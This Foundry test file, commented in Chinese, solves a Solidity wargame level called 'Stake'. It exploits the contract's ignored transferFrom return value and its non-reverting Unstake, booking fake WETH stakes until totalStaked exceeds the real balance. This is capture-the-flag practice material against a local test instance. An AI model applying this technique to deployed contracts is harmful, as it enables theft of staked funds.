// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {StakeFactory} from "../src/levels/StakeFactory.sol";
import {Stake} from "../src/levels/Stake.sol";
import {IERC20} from "openzeppelin-contracts-08/token/ERC20/IERC20.sol";

// Level 36: Stake —— 虚假记账
// StakeWETH 忽略 transferFrom 返回值（无 WETH 也能记账）；Unstake 提款失败不回滚状态
// ① player 存 0.002 ETH（真实余额 + Stakers 标记）
// ② player 虚增 1 ETH WETH stake → Unstake 全部：提款失败但 UserStake 清零、totalStaked 归零
// ③ attacker2 虚增 2 ETH WETH stake（不提）→ totalStaked(2) > balance(0.002) ✓
contract Level36_Stake_Test is Test {
    address public player = makeAddr("player");
    address public attacker2 = makeAddr("attacker2");
    StakeFactory public factory;
    Stake public instance;
    IERC20 public dweth;

    function setUp() public {
        factory = new StakeFactory();
        instance = Stake(payable(factory.createInstance(player)));
        dweth = IERC20(instance.WETH());
    }

    function test_Solve() public {
        // ① player 真实存 ETH
        vm.deal(player, 0.002 ether);
        vm.prank(player);
        instance.StakeETH{value: 0.002 ether}();
        assertTrue(instance.Stakers(player), "player should be staker");
        assertEq(instance.UserStake(player), 0.002 ether);

        // ② player 虚增 1 ETH WETH（allowance 通过、transferFrom 失败被忽略）
        vm.startPrank(player);
        dweth.approve(address(instance), 1 ether);
        instance.StakeWETH(1 ether);
        assertEq(instance.UserStake(player), 1.002 ether, "fake WETH stake not recorded");

        // ③ player Unstake 全部：call 提款失败（余额只有 0.002）但状态已清零
        instance.Unstake(1.002 ether);
        vm.stopPrank();
        assertEq(instance.UserStake(player), 0, "player stake should be zeroed");
        assertEq(address(instance).balance, 0.002 ether, "balance unchanged (withdraw call failed)");

        // ④ attacker2 虚增 2 ETH WETH：撑起 totalStaked
        vm.startPrank(attacker2);
        dweth.approve(address(instance), 2 ether);
        instance.StakeWETH(2 ether);
        vm.stopPrank();

        assertEq(instance.totalStaked(), 2 ether, "totalStaked should be 2 (fake)");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 36 not cleared"
        );
    }
}
